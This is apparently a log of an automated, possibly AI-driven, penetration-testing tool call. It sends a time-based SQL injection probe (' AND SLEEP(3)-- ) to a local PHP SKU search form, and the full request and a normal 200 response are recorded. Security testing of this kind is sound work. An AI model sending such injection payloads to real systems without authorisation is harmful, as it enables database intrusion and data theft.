# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: search_sqli_sleep_probe
- **Call ID**: 3KujgNEG9XT5p25rpCmx2gRugvZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'search=article'' AND SLEEP(3)-- '
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (289 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 36
Content-Type: application/x-www-form-urlencoded

search=article%27+AND+SLEEP%283%29--
[info] remote 127.0.0.1:8081 is open
[info] dns: 111ns, connect: 233.852µs, server: 16.078937ms, total: 16.663866ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:289] saved to /home/djx/yakit-projects/temp/http-request-1665513115.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-504259249.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 12:54:17 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
